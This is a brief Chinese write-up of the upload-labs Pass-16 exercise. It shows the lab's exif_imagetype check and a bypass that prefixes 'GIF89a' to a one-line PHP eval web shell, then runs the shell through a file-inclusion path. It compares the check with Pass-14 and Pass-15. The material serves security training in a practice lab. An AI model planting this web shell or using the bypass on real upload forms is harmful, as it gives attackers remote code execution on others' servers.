# upload-labs Pass-16 exif_imagetype

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-16 |
| 校验 | `exif_imagetype()` |
| 绕过 | 图片马 + 文件包含 |
| 依赖 | **php_exif 扩展** |

## 一、源码

```php
function isImage($filename){
    $image_type = exif_imagetype($filename);   // ★ 读文件头魔数
    switch ($image_type) {
        case IMAGETYPE_GIF:  return "gif";
        case IMAGETYPE_JPEG: return "jpg";
        case IMAGETYPE_PNG:  return "png";
        default: return false;
    }
}
```

**`exif_imagetype` 只读文件开头的魔数**（比 `getimagesize` 更宽松）。

## 二、绕过

**`GIF89a` 开头就够了：**

```
GIF89a<?php @eval($_POST['cmd']); ?>
```

**保存为 `.gif`。**

## 三、利用

**同样需要文件包含：**

```
?filename=../upload/xxx.gif
```

## 四、Pass-14/15/16 三者对比

| | Pass-14 | Pass-15 | **Pass-16** |
| --- | --- | --- | --- |
| 检测函数 | `fread 2 字节` | `getimagesize` | **`exif_imagetype`** |
| 严格程度 | 最松 | 最严 | 中 |
| 图片马要求 | 加 `GIF89a` 即可 | 要真实图片 | 加 `GIF89a` 即可 |
| 都需要 | 文件包含 | 文件包含 | **文件包含** |

## 五、一句话

> **三种检测，同一个归宿：图片马 + 文件包含。**
